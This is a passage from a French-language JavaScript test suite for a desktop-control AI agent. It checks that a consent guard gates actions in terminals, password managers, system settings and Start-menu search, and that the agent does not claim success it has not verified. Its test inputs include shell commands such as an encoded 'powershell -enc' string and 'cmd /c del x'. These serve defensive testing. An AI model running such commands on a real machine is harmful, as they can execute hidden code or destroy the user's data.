        ['linux', { nom: 'keepassxc', classe: 'KeePassXC' }, /^agir dans KeePassXC, un gestionnaire de mots de passe$/], ['linux', { nom: 'gnome-control-center', classe: 'Gnome-control-center' }, /^agir dans les Paramètres de GNOME, où se règle le système$/],
        ['darwin', { nom: 'Terminal', classe: 'com.apple.Terminal' }, /^agir dans le Terminal, un terminal/], ['darwin', { nom: 'iTerm2', classe: 'com.googlecode.iterm2' }, /^agir dans iTerm/], ['darwin', { nom: '1Password', classe: 'com.1password.1password' }, /^agir dans 1Password, un gestionnaire de mots de passe$/],
        ['darwin', { nom: 'System Settings', classe: 'com.apple.systempreferences' }, /^agir dans les Réglages Système, où se règle le système$/]];
      const libresA = [['win32', { nom: 'EXCEL', classe: 'XLMAIN' }], ['win32', { nom: 'explorer', classe: 'CabinetWClass' }], ['win32', { nom: 'electron', classe: 'Chrome_WidgetWin_1' }], ['linux', { nom: 'firefox', classe: 'firefox' }], ['linux', { nom: 'libreoffice', classe: 'libreoffice-calc' }],
        ['darwin', { nom: 'Safari', classe: 'com.apple.Safari' }], ['linux', { nom: 'Terminal', classe: 'com.apple.Terminal' }], ['darwin', { nom: 'regedit', classe: '' }], ['win32', null], ['linux', undefined], ['darwin', {}]];
      const malA = tenuesA.filter(([pf, a, re]) => !re.test(carteApp(pf, a))).map(x => [x[0], x[1].nom, carteApp(x[0], x[1])]), malL = libresA.filter(([pf, a]) => carteApp(pf, a));
      chk(!malA.length && !malL.length,
        'une action qui irait à un terminal, un gestionnaire de mots de passe, les réglages du système ou l\'éditeur du registre demande l\'accord, d\'après une liste fermée par système ; ni une autre application, ni une inconnue, ni celle d\'un autre système', { malA, malL });
      /* une fois par application et par tâche ; une autre de la liste demande à son tour ; refusée, elle l'est pour la
         tâche, même au bout d'un glisser ; un glisser d'une application de la liste à une autre, une carte par bout */
      const ga = G.nouvelleGarde({ tache: 'range mes fichiers', plateforme: 'linux' }), suiteA = [];
      const T = { nom: 'konsole', classe: 'konsole' }, K = { nom: 'keepassxc', classe: 'KeePassXC' }, F = { nom: 'nautilus', classe: 'org.gnome.Nautilus' };
      const pasA = (g, apps, oui) => { if (typeof g.applications !== 'function') { suiteA.push('?'); return {}; } const v = g.applications(apps); suiteA.push(v.refus ? 'refus' : v.demande ? 'carte' : '-'); if (v.demande) g.repondre(v, oui); return v; };
      pasA(ga, [T], true); pasA(ga, [T]); pasA(ga, [F]); pasA(ga, [null]); pasA(ga, [undefined, F]);
      const nonK = pasA(ga, [K], false), encoreK = pasA(ga, [K]), versK = pasA(ga, [F, K]); pasA(ga, [T]);
      const gb = G.nouvelleGarde({ tache: 'une tâche', plateforme: 'linux' }), bouts = [pasA(gb, [T, K], true), pasA(gb, [T, K], true), pasA(gb, [T, K])].map(v => v.demande ? v.demande.action : v.refus || '-');
      chk(suiteA.join() === 'carte,-,-,-,-,carte,refus,refus,-,carte,carte,-'
        && /^Non jouée : la personne refuse que tu agisses dans KeePassXC \(un gestionnaire de mots de passe\)\. N'y fais rien dans cette tâche\. Pour agir ailleurs, clique d'abord dans une autre fenêtre/.test((nonK.demande || {}).erreur || '')
        && /^Non jouée : la personne a déjà refusé que tu agisses dans KeePassXC dans cette tâche\./.test(encoreK.refus || '') && versK.refus === encoreK.refus && /Konsole/.test(bouts[0]) && /KeePassXC/.test(bouts[1]) && bouts[2] === '-',
        'une application de la liste demande une fois par tâche ; une autre demande à son tour ; refusée, elle l\'est pour toute la tâche, même au bout d\'un glisser ; un glisser entre deux d\'entre elles, une carte par bout', { suiteA, nonK: nonK.demande, encoreK: encoreK.refus, bouts });
    }
    {
      /* dans la boucle (bureau/pilote.cjs), sur un faux écran : le raccourci refusé n'est pas joué, ni le reste de son
         tour, et Claude reçoit une erreur qui le dit ; l'adresse de courriel acceptée est tapée, puis n'est plus
         redemandée ; un collage refusé n'est pas joué ; le raccourci repris plus tard est refusé sans carte ; Claude sait
         que ces gestes attendent l'accord */
      let P = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
      const joues = [], cartes = [];
      const ecranG = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async (nom, e) => { joues.push(nom + (e && e.text ? ':' + e.text : '')); return { texte: 'OK' }; } };
      claude.scenario = tour => tour === 0 ? [action('g1', 'key', { text: 'ctrl+alt+t' }), action('g2', 'type', { text: 'bonjour' })]
        : tour === 1 ? [action('g3', 'type', { text: 'inconnu@ailleurs.fr' }), action('g4', 'key', { text: 'ctrl+v' })]
        : tour === 2 ? [action('g5', 'type', { text: ' inconnu@ailleurs.fr, comme sur exemple.com' }), action('g6', 'key', { text: 'ctrl+alt+t' })]
        : [{ type: 'text', text: 'Fini.' }];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let res = null;
      try {
        res = await P.piloter({ tache: 'écris un mot sur exemple.com', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: ecranG, plateforme: 'linux', progres: () => {},
          presse: () => ' voir colle.io', accord: async q => { cartes.push(q); return !/terminal|colle/.test(q); } });
      } catch (e) { res = { fin: 'exception', texte: String(e && e.message || e) }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const rq = claude.requetes.slice(), dernier = k => (((rq[k] || { corps: {} }).corps.messages || []).slice(-1)[0] || { content: [] }).content;
      const t0 = dernier(1), t1 = dernier(2), t2 = dernier(3), de = (l, id) => (Array.isArray(l) && l.find(x => x.tool_use_id === 'toolu_' + id)) || {};
      chk(res.fin === 'fait' && rq.length === 4 && cartes.join(' | ') === 'ouvrir un terminal (Ctrl+Alt+T) | taper l\'adresse de courriel « inconnu@ailleurs.fr », qui n\'est pas dans votre tâche | coller l\'adresse « colle.io », qui n\'est pas dans votre tâche'
        && joues.join(' | ') === 'type:inconnu@ailleurs.fr | type: inconnu@ailleurs.fr, comme sur exemple.com' && res.actions === 2
        && de(t0, 'g1').is_error === true && /^Non jouée : la personne refuse ce raccourci \(Ctrl\+Alt\+T\), qui ouvre une invite ou un terminal\./.test(de(t0, 'g1').content) && de(t0, 'g2').is_error === true && /plus tôt dans ce tour/.test(de(t0, 'g2').content)
        && de(t1, 'g3').content === 'OK' && de(t1, 'g4').is_error === true && /^Non jouée : la personne refuse que tu colles le presse-papiers/.test(de(t1, 'g4').content) && !/colle\.io/.test(JSON.stringify(rq.map(q => q.corps.messages)))
        && de(t2, 'g5').content === 'OK' && de(t2, 'g6').is_error === true && /a déjà refusé ce raccourci/.test(de(t2, 'g6').content)
        && /attendent toujours l'accord de la personne/.test(JSON.stringify((rq[0] || { corps: {} }).corps.system || '')),
        'dans la boucle du pilotage, chaque action passe par la garde, par la carte de l\'accord : un raccourci refusé n\'est pas joué, ni le reste de son tour, et Claude reçoit une erreur claire ; une adresse acceptée est tapée, puis plus redemandée ; un collage refusé n\'est pas joué ; Claude le sait', { fin: res.fin, texte: res.texte, n: rq.length, cartes, joues, t0: Array.isArray(t0) && t0.map(x => [x.tool_use_id, x.is_error, x.content]), t1: Array.isArray(t1) && t1.map(x => [x.tool_use_id, x.is_error, x.content]), t2: Array.isArray(t2) && t2.map(x => [x.tool_use_id, x.is_error, x.content]) });
    }
    {
      /* l'application qui recevrait l'action (I37), dans la boucle (bureau/pilote.cjs) : un faux écran sous Windows, où
         Windows Terminal est au premier plan, Excel à gauche et KeePassXC en bas ; un clic met au premier plan ce qu'il
         touche. Claude tape d'abord (au terminal) : une carte, « Non », ni la frappe ni la suite du tour ; la touche
         suivante est refusée sans carte, de même un clic sur le terminal ; un clic sur Excel est joué, et la frappe qui
         le suit va à Excel, sans carte ; un clic sur KeePassXC : une carte, « Oui », puis plus de carte pour lui, au
         clavier comme au bout d'un glisser. Seules les actions d'entrée font lire l'application */
      let P = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
      const TERM = { nom: 'WindowsTerminal', classe: 'CASCADIA_HOSTING_WINDOW_CLASS' }, KEE = { nom: 'KeePassXC', classe: 'Qt5QWindowIcon' }, XLS = { nom: 'EXCEL', classe: 'XLMAIN' };
      const plan = { devant: TERM }, sousPoint = p => !p ? plan.devant : p[1] >= 500 ? KEE : p[0] < 500 ? XLS : TERM;
      const lus = [], joues = [], cartes = [];
      const ecranA = {
        capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }),
        destinataires: async cs => { lus.push(cs.map(c => c.clavier ? 'clavier' : JSON.stringify(c.point)).join('+')); return cs.map(c => c.clavier ? plan.devant : sousPoint(c.point)); },
        agir: async (nom, e) => { joues.push(nom + (e && e.text ? ':' + e.text : '')); if (/click/.test(nom) && e && e.coordinate) plan.devant = sousPoint(e.coordinate); return /^(screenshot|zoom)$/.test(nom) ? { image: { media: 'image/jpeg', data: '/9j/BBBB' } } : { texte: 'OK' }; }
      };
      claude.scenario = tour => tour === 0 ? [action('a1', 'screenshot'), action('a2', 'type', { text: 'dir' }), action('a3', 'left_click', { coordinate: [100, 100] })]
        : tour === 1 ? [action('a4', 'key', { text: 'Return' })]
        : tour === 2 ? [action('a5', 'left_click', { coordinate: [100, 100] }), action('a6', 'type', { text: 'bonjour' })]
        : tour === 3 ? [action('a7', 'left_click', { coordinate: [700, 100] })]
        : tour === 4 ? [action('a8', 'left_click', { coordinate: [100, 600] }), action('a9', 'type', { text: 'x' }), action('a10', 'key', { text: 'ctrl+c' })]
        : tour === 5 ? [action('a11', 'left_click_drag', { start_coordinate: [100, 100], coordinate: [100, 600] })]
        : [{ type: 'text', text: 'Fini.' }];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      const n0 = claude.requetes.length;
      let res = null;
      try { res = P ? await P.piloter({ tache: 'remplis le tableau', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: ecranA, plateforme: 'win32', progres: () => {}, accord: async q => { cartes.push(q); return /KeePassXC/.test(q); } }) : { fin: 'absent' }; }
      catch (e) { res = { fin: 'exception', texte: String(e && e.message || e) }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const rq = claude.requetes.slice(n0), toutes = [].concat(...rq.map(q => ((q.corps.messages || []).slice(-1)[0] || { content: [] }).content).filter(Array.isArray));
      const de = id => toutes.find(x => x.tool_use_id === 'toolu_' + id) || {};
      chk(res.fin === 'fait' && rq.length === 7 && cartes.join(' | ') === 'agir dans Windows Terminal, un terminal, qui lance des commandes | agir dans KeePassXC, un gestionnaire de mots de passe'
        && joues.join(' | ') === 'screenshot | left_click | type:bonjour | left_click | type:x | key:ctrl+c | left_click_drag' && res.actions === 7
        && lus.join(' | ') === 'clavier | clavier | [100,100] | clavier | [700,100] | [100,600] | clavier | clavier | [100,100]+[100,600]'
        && de('a2').is_error === true && /^Non jouée : la personne refuse que tu agisses dans Windows Terminal \(un terminal\)\./.test(de('a2').content) && de('a3').is_error === true && /plus tôt dans ce tour/.test(de('a3').content)
        && de('a4').is_error === true && /^Non jouée : la personne a déjà refusé que tu agisses dans Windows Terminal dans cette tâche\./.test(de('a4').content) && de('a7').is_error === true && /a déjà refusé que tu agisses dans Windows Terminal/.test(de('a7').content)
        && ['a5', 'a6', 'a8', 'a9', 'a10', 'a11'].every(k => de(k).content === 'OK' && !de(k).is_error)
        && /toute action dans un terminal, un gestionnaire de mots de passe, les réglages du système ou l'éditeur du registre/.test(JSON.stringify((rq[0] || { corps: {} }).corps.system || '')),
        'dans la boucle, l\'application qui recevrait chaque action d\'entrée est lue (le premier plan pour le clavier, le point visé pour la souris) : un terminal refusé ne reçoit plus rien de la tâche, sans nouvelle carte ; un clic ailleurs reste permis ; un gestionnaire de mots de passe accepté ne redemande plus ; Claude le sait', { fin: res.fin, texte: res.texte, n: rq.length, cartes, joues, lus, actions: res.actions, resultats: toutes.map(x => [x.tool_use_id, x.is_error, x.content]) });
    }
    claude.requetes.length = 0;
  }
  console.log('═══ LE PILOTAGE QUI VÉRIFIE, ATTEND L\'ÉCRAN POSÉ ET TAPE JUSTE (dans Node seul)');
  {
    /* (02/12/2026) Un essai réel : « active le mode sombre de Windows » ; le modèle a cliqué deux fois, vu un écran sombre
       (il l'était déjà) et dit « activé avec succès ». Puis ce que la relecture du pilotage a trouvé : une réponse sans
       appel prise pour une fin, une réponse coupée prise pour une réussite, un appel sans identifiant, la capture prise
       400 ms après un clic, un retour à la ligne tapé comme Entrée (qui envoie un message), des noms de touches inconnus,
       une commande lancée par la recherche du menu Démarrer sans aucune garde, le Gestionnaire des tâches, une fenêtre en
       administrateur qui jette les entrées sans rien dire */
    let P = null, G = null, E = null;
    try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    try { G = require(path.join(__dirname, '..', 'bureau', 'garde.cjs')); } catch (e) { }
    try { E = require(path.join(__dirname, '..', 'bureau', 'ecran.cjs')); } catch (e) { }
    if (!P || !G || !E) chk(false, 'le pilotage, ses garde-fous et son écran (bureau/pilote.cjs, garde.cjs, ecran.cjs) se chargent dans Node', { P: !!P, G: !!G, E: !!E });
    else {
      const ecranV = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async () => ({ texte: 'OK' }) };
      const ouvert = fo => ({ url: fo.url, cle: 'nvapi-essai', modele: 'nvidia/essai', nom: 'NVIDIA' });
      const sansId = (nom, args) => ({ type: 'function', function: { name: nom, arguments: JSON.stringify(args || {}) } });
      /* la boucle au format OpenAI : une réponse qui parle au lieu d'agir reçoit une relance, une fois ; des appels sans
         identifiant en reçoivent un, que leurs réponses reprennent ; puis « terminer » */
      const foR = await fauxOuvert(tour => tour === 0 ? { texte: 'J\'ouvre les Paramètres.' } : tour === 1 ? [sansId('cliquer', { x: 500, y: 500 }), sansId('taper', { texte: 'sombre' })]
        : [appelO('r3', 'terminer', { resume: 'C\'était déjà le cas : le mode sombre était activé.' })]);
      let rR = null; try { rR = await P.piloter({ tache: 'active le mode sombre de Windows', ouvert: ouvert(foR), ecran: ecranV, plateforme: 'win32', progres: () => {}, accord: async () => true }); } catch (e) { rR = { fin: 'exception', texte: e.message }; }
      foR.fermer();
      const m1 = ((foR.requetes[1] || {}).corps || {}).messages || [], m2 = ((foR.requetes[2] || {}).corps || {}).messages || [], sys0 = ((((foR.requetes[0] || {}).corps || {}).messages || [])[0] || {}).content || '';
      const relance = m1[m1.length - 1] || {}, parle = m1[m1.length - 2] || {};
      const asst = m2.find(m => m.role === 'assistant' && Array.isArray(m.tool_calls)) || { tool_calls: [] }, ids = asst.tool_calls.map(c => c.id), reps = m2.filter(m => m.role === 'tool').map(m => m.tool_call_id);
      chk(rR && rR.fin === 'fait' && /déjà le cas/.test(rR.texte) && foR.requetes.length === 3 && relance.role === 'user' && /^Appelle une fonction pour agir, ou `terminer`/.test(String(relance.content)) && parle.role === 'assistant' && /J'ouvre les Paramètres/.test(String(parle.content))
        && ids.length === 2 && ids.every(x => typeof x === 'string' && x) && new Set(ids).size === 2 && JSON.stringify(reps) === JSON.stringify(ids) && asst.tool_calls.every(c => c.type === 'function'),
        'au format OpenAI, une réponse qui parle sans appeler de fonction n\'est pas une fin : elle reçoit une relance, une fois ; des appels sans identifiant en reçoivent un, que leurs réponses reprennent (la demande suivante n\'est pas refusée)', { rR, n: foR.requetes.length, relance, parle, ids, reps });
      /* deux réponses sans appel de suite finissent la tâche ; une réponse coupée par sa longueur (format OpenAI, ou
         max_tokens chez Claude) est une erreur, jamais une réussite */
      const foT = await fauxOuvert(() => ({ texte: 'Voilà.' })), foL = await fauxOuvert(() => ({ texte: 'Le mode sombre est activé et', fin: 'length' }));
      let rT = null, rL = null, rC = null;
      try { rT = await P.piloter({ tache: 'une tâche', ouvert: ouvert(foT), ecran: ecranV, plateforme: 'win32', progres: () => {}, accord: async () => true }); } catch (e) { rT = { fin: 'exception', texte: e.message }; }
      try { rL = await P.piloter({ tache: 'une tâche', ouvert: ouvert(foL), ecran: ecranV, plateforme: 'win32', progres: () => {}, accord: async () => true }); } catch (e) { rL = { fin: 'exception', texte: e.message }; }
      foT.fermer(); foL.fermer();
      claude.scenario = () => [{ type: 'text', text: 'Le mode sombre est activé et' }]; claude.stop = () => 'max_tokens';
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      try { rC = await P.piloter({ tache: 'active le mode sombre de Windows', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: ecranV, plateforme: 'win32', progres: () => {}, accord: async () => true }); } catch (e) { rC = { fin: 'exception', texte: e.message }; }
      finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; claude.stop = null; }
      const sysC = JSON.stringify(((claude.requetes[claude.requetes.length - 1] || { corps: {} }).corps.system) || '');
      chk(rT && rT.fin === 'fait' && rT.texte === 'Voilà.' && foT.requetes.length === 2 && rL && rL.fin === 'erreur' && /coupée/.test(rL.texte) && foL.requetes.length === 1 && rC && rC.fin === 'erreur' && /coupée/.test(rC.texte),
        'deux réponses sans appel de suite finissent la tâche ; une réponse coupée par sa longueur (finish_reason « length », max_tokens chez Claude) est une erreur dite simplement, jamais une réussite', { rT, nT: foT.requetes.length, rL, nL: foL.requetes.length, rC });
      chk(/c'était déjà le cas/.test(P.SYSTEME) && /capture neuve/.test(P.SYSTEME) && /c'était déjà le cas/.test(P.SYSTEME_OUVERT || '') && /capture neuve/.test(P.SYSTEME_OUVERT || '') && /c'était déjà le cas/.test(sys0) && /c\\u0027était déjà le cas|c'était déjà le cas/.test(sysC),
        'les deux boucles demandent de vérifier avant de dire « fait » : regarder une capture neuve, dire « c\'était déjà le cas » si l\'écran le montrait déjà, ne jamais dire un changement qu\'il n\'a pas vu', { sys0: String(sys0).slice(-400), sysC: sysC.slice(-400) });
      /* l'écran qui se pose : au moins 500 ms après l'action, puis deux empreintes pareilles ; 2,5 s au plus ; l'arrêt le
         coupe ; des niveaux de gris presque pareils (un curseur qui clignote) le sont */
      const suite = ['A', 'B', 'B', 'B'], lues = []; let k = 0;
      const t0 = Date.now(), st1 = typeof P.attendreStable === 'function' ? await P.attendreStable({ empreinte: async () => { lues.push(Date.now() - t0); return suite[Math.min(k++, 3)]; } }, null, t0) : null;
      const t1 = Date.now(), st2 = typeof P.attendreStable === 'function' ? await P.attendreStable({ empreinte: async () => String(Math.random()) }, null, t1) : null, d2 = Date.now() - t1;
      const ac = new AbortController(); setTimeout(() => ac.abort(), 150);
      const t3 = Date.now(), st3 = typeof P.attendreStable === 'function' ? await P.attendreStable({ empreinte: async () => String(Math.random()) }, ac.signal, t3).then(() => 'fini', e => e && e.arret ? 'arrêté' : String(e)) : null, d3 = Date.now() - t3;
      const gris = (n, v) => Buffer.alloc(n, v), unPeu = gris(2000, 100), beaucoup = gris(2000, 100); unPeu[7] = 200; for (let i = 0; i < 100; i++) beaucoup[i * 3] = 220;
      chk(!!st1 && st1.stable === true && st1.lectures === 3 && lues[0] >= 480 && st1.ms >= 1000 && !!st2 && st2.stable === false && d2 >= 2400 && d2 < 3300 && st3 === 'arrêté' && d3 < 600
        && typeof P.pareilles === 'function' && P.pareilles(gris(2000, 100), unPeu) && !P.pareilles(gris(2000, 100), beaucoup),
        'l\'écran posé : au moins 500 ms après l\'action, puis de petites empreintes comparées toutes les 300 ms jusqu\'à deux pareilles ; 2,5 s au plus ; l\'arrêt de la tâche coupe l\'attente ; un pixel qui clignote ne compte pas, une fenêtre qui s\'ouvre si', { st1, lues, st2, d2, st3, d3 });
      /* dans les deux boucles : après un clic, la capture qui suit attend l'écran posé (au format OpenAI, la capture de fin
         de tour ; chez Claude, son screenshot) */
      const journal = [], tA = Date.now(); let e2 = 0;
      const ecranE = { capturer: async () => { journal.push(['capture', Date.now() - tA]); return { media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }; },
        agir: async nom => { journal.push([nom, Date.now() - tA]); return nom === 'screenshot' ? { image: { media: 'image/jpeg', data: '/9j/BBBB' } } : { texte: 'OK' }; },
        empreinte: async () => { journal.push(['empreinte', Date.now() - tA]); return ['X', 'Y', 'Y'][Math.min(e2++, 2)]; } };
      const foE = await fauxOuvert(tour => tour === 0 ? [appelO('e1', 'cliquer', { x: 100, y: 100 })] : [appelO('e2', 'terminer', { resume: 'Ouvert.' })]);
      let rE = null; try { rE = await P.piloter({ tache: 'ouvre les paramètres', ouvert: ouvert(foE), ecran: ecranE, plateforme: 'win32', progres: () => {}, accord: async () => true }); } catch (e) { rE = { fin: 'exception', texte: e.message }; }
      foE.fermer();
      const jO = journal.slice(), clic = jO.find(x => x[0] === 'left_click'), apres = jO.filter(x => x[0] === 'capture' && clic && x[1] > clic[1]), lectO = jO.filter(x => x[0] === 'empreinte');
      journal.length = 0; e2 = 0;
      claude.scenario = tour => tour === 0 ? [action('s1', 'left_click', { coordinate: [10, 10] }), action('s2', 'screenshot')] : [{ type: 'text', text: 'Fini.' }];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let rS = null; try { rS = await P.piloter({ tache: 'ouvre les paramètres', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', ecran: ecranE, plateforme: 'win32', progres: () => {}, accord: async () => true }); } catch (e) { rS = { fin: 'exception', texte: e.message }; }
      finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const jC = journal.map(x => x[0]), iClic = jC.indexOf('left_click'), iShot = jC.indexOf('screenshot'), clicC = journal[iClic], shotC = journal[iShot];
      chk(rE && rE.fin === 'fait' && apres.length === 1 && apres[0][1] - clic[1] >= 500 && lectO.length >= 2 && lectO.every(x => x[1] > clic[1] && x[1] <= apres[0][1]) && jO.indexOf(apres[0]) > jO.indexOf(lectO[lectO.length - 1])
        && rS && rS.fin === 'fait' && iClic >= 0 && iShot > iClic && jC.slice(iClic, iShot).filter(x => x === 'empreinte').length >= 2 && shotC[1] - clicC[1] >= 500,
        'après un clic, la capture qui suit attend l\'écran posé, au format OpenAI (la capture de fin de tour) comme chez Claude (son screenshot) : 500 ms au moins, et des empreintes jusqu\'à deux pareilles', { rE, rS, jO, jC });
      /* taper : un retour à la ligne au milieu du texte est Maj+Entrée (une nouvelle ligne, pas l'envoi d'un message) ;
         le dernier, à la fin du texte, reste Entrée ; une tabulation, Tab ; le même sur les trois systèmes */
      const mx = typeof E.morceaux === 'function' ? E.morceaux('Bonjour Paul,\nà demain.\tFin\n') : null, my = typeof E.morceaux === 'function' ? E.morceaux('a\r\nb\n\n') : null;
      const notes = [], ecN = new E.Ecran({ noter: c => notes.push(c) });
      let errN = ''; try { await ecN.agir('type', { text: 'un\ndeux\n' }); } catch (e) { errN = e.message; }
      const bas = c => c.haut === false || c.bas === true, maj = c => c.vk === 0x10 || c.k === 'Shift_L' || c.k === 56, entree = c => c.vk === 0x0d || c.k === 'Return' || c.k === 36;
      const seqN = notes.map(c => c.f === 'texte' ? 'T:' + c.t : (maj(c) ? 'Maj' : entree(c) ? 'Entrée' : '?') + (bas(c) ? '↓' : '↑')).join(',');
      chk(JSON.stringify(mx) === JSON.stringify([{ texte: 'Bonjour Paul,' }, { touche: 'shift+Return' }, { texte: 'à demain.' }, { touche: 'Tab' }, { texte: 'Fin' }, { touche: 'Return' }])
        && JSON.stringify(my) === JSON.stringify([{ texte: 'a' }, { touche: 'shift+Return' }, { texte: 'b' }, { touche: 'shift+Return' }, { touche: 'Return' }])
        && !errN && seqN === 'T:un,Maj↓,Entrée↓,Entrée↑,Maj↑,T:deux,Entrée↓,Entrée↑',
        'taper un texte : un retour à la ligne au milieu est Maj+Entrée (une nouvelle ligne : Entrée seule enverrait un message de Teams ou validerait un formulaire), le dernier, à la fin du texte, reste Entrée ; une tabulation est Tab', { mx, my, errN, seqN });
      /* les noms de touches : la touche Windows seule sous ses autres noms, le son et la musique, le pavé numérique ; dits au
         modèle de la boucle au format OpenAI */
      const nomsT = ['Super_L', 'win', 'cmd', 'XF86AudioRaiseVolume', 'XF86AudioLowerVolume', 'XF86AudioMute', 'XF86AudioPlay', 'XF86AudioNext', 'XF86AudioPrev', 'KP_Add', 'KP_Subtract'].map(n => { try { return E.nomTouche(n).nom || 'car'; } catch (e) { return 'inconnue'; } });
      const vks = E.VK ? ['super', 'XF86AudioRaiseVolume', 'XF86AudioLowerVolume', 'XF86AudioMute', 'XF86AudioPlay', 'XF86AudioNext', 'XF86AudioPrev', 'KP_Add', 'KP_Subtract'].map(n => E.VK[n]) : [];
      const descT = ((P.FONCTIONS_ECRAN.find(f => f.function.name === 'touches') || {}).function || {}).description || '';
      let errK = ''; try { await ecN.agir('key', { text: 'Super_L' }); await ecN.agir('key', { text: 'XF86AudioRaiseVolume' }); } catch (e) { errK = e.message; }
      chk(nomsT.join() === 'super,super,super,XF86AudioRaiseVolume,XF86AudioLowerVolume,XF86AudioMute,XF86AudioPlay,XF86AudioNext,XF86AudioPrev,KP_Add,KP_Subtract' && vks.join() === [0x5b, 0xaf, 0xae, 0xad, 0xb3, 0xb0, 0xb1, 0x6b, 0x6d].join()
        && !errK && /XF86AudioRaiseVolume/.test(descT) && /« super » \(la touche Windows seule\)/.test(descT),
        'les noms de touches : la touche Windows seule (« Super_L », « win »), le volume et la musique (XF86Audio…), le pavé numérique (KP_Add…), avec leurs codes de Windows ; le modèle de la boucle au format OpenAI les connaît', { nomsT, vks, errK, descT });
      /* la recherche du menu Démarrer : une commande qui y est tapée (en morceaux, collée, ou validée par Entrée après une
         frappe partie avant son ouverture) attend l'accord, la carte montrant le texte ; refusée, toute commande y est
         refusée pour la tâche ; le nom d'une application n'y demande rien, ni une commande tapée ailleurs, ni sous Linux */
      const S = { nom: 'SearchHost', classe: 'Windows.UI.Core.CoreWindow' }, N = { nom: 'notepad', classe: 'Notepad' };
      const g6 = G.nouvelleGarde({ tache: 'active le mode sombre', plateforme: 'win32' }), seq6 = [];
      const pas6 = (nom, e, apps, oui, o) => { const x = g6.examiner(nom, e, Object.assign({ apps: apps }, o || {})); if (x.demande && oui !== undefined) g6.repondre(x, oui); if (!x.refus && (!x.demande || oui)) g6.jouee(x); seq6.push(x.refus ? 'refus' : x.demande ? 'carte' : '-'); return x; };
      pas6('type', { text: 'calculatrice' }, [S]); g6.jouee(null); pas6('type', { text: 'paramètres' }, [S]); g6.jouee(null);
      pas6('type', { text: 'powershell -c Get-Process' }, [N]); g6.jouee(null);
      pas6('type', { text: 'power' }, [S]); const morceau6 = pas6('type', { text: 'shell -c dir' }, [S], true); pas6('key', { text: 'Return' }, [S]); g6.jouee(null);
      pas6('type', { text: 'cmd /c del x' }, [N]); const entree6 = pas6('key', { text: 'Return' }, [S], false); g6.jouee(null);
      const encore6 = pas6('type', { text: 'wsl' }, [S]);
      const g7 = G.nouvelleGarde({ tache: 'une tâche', plateforme: 'win32' }), colle7 = g7.examiner('key', { text: 'ctrl+v' }, { presse: () => 'powershell -enc QQBCAEMA', apps: [S] });
      const linux6 = G.nouvelleGarde({ tache: 'une tâche', plateforme: 'linux' }).examiner('type', { text: 'cmd /c dir' }, { apps: [S] });
      chk(seq6.join() === '-,-,-,-,carte,-,-,carte,refus' && /^lancer « powershell -c dir » depuis la recherche du menu Démarrer/.test((morceau6.demande || {}).action || '') && /^lancer « cmd \/c del x » depuis la recherche du menu Démarrer/.test((entree6.demande || {}).action || '')
        && /^Non jouée : la personne refuse que tu lances une commande depuis la recherche du menu Démarrer/.test((entree6.demande || {}).erreur || '') && /^Non jouée : la personne a déjà refusé une commande dans la recherche du menu Démarrer/.test(encore6.refus || '')
        && !!colle7.demande && /powershell -enc QQBCAEMA/.test(colle7.demande.action) && !/QQBCAEMA/.test(colle7.demande.erreur) && !linux6.demande && !linux6.refus,
        'une commande tapée dans la recherche du menu Démarrer (en morceaux, collée, ou validée par Entrée) attend l\'accord ; refusée, toute commande y est refusée pour la tâche ; « calculatrice » ou « paramètres » n\'y demandent rien, ni une commande tapée dans le Bloc-notes', { seq6, morceau6: morceau6.demande, entree6: entree6.demande, encore6: encore6.refus, colle7: colle7.demande, linux6 });
      const gT = G.nouvelleGarde({ tache: 'une tâche', plateforme: 'win32' }), appT = gT.applications([{ nom: 'Taskmgr', classe: 'TaskManagerWindow' }]), lanT = gT.lancer({ programme: false, nom: 'Gestionnaire des tâches' });
      chk(/^agir dans le Gestionnaire des tâches, qui lance des commandes/.test(((appT || {}).demande || {}).action || '') && /^ouvrir « Gestionnaire des tâches »/.test(((lanT || {}).demande || {}).action || ''),
        'le Gestionnaire des tâches (son « Exécuter une nouvelle tâche » lance une commande) demande l\'accord, une fois par tâche, comme un terminal ; lancé par son nom aussi', { appT, lanT });
      /* dans la boucle : une fenêtre en administrateur ne reçoit rien (Windows jetterait les entrées sans rien dire), le
         modèle le sait, et la suite du tour n'est pas jouée ; une commande tapée dans la recherche du menu Démarrer passe
         par la carte (refusée, elle n'est pas tapée) ; le nom d'une application y est tapé sans carte */
      const joues9 = [], cartes9 = [];
      const ecran9 = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }),
        destinataires: async cs => cs.map(c => c.clavier ? S : { nom: 'notepad', classe: 'Notepad', admin: true }),
        agir: async (nom, e) => { joues9.push(nom + (e && e.text ? ':' + e.text : '')); return { texte: 'OK' }; } };
      claude.scenario = tour => tour === 0 ? [action('h1', 'left_click', { coordinate: [100, 100] }), action('h2', 'type', { text: 'x' })]
        : tour === 1 ? [action('h3', 'type', { text: 'cmd /c whoami' })] : tour === 2 ? [action('h4', 'type', { text: 'calculatrice' })] : [{ type: 'text', text: 'Fini.' }];
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      const n9 = claude.requetes.length; let r9 = null;
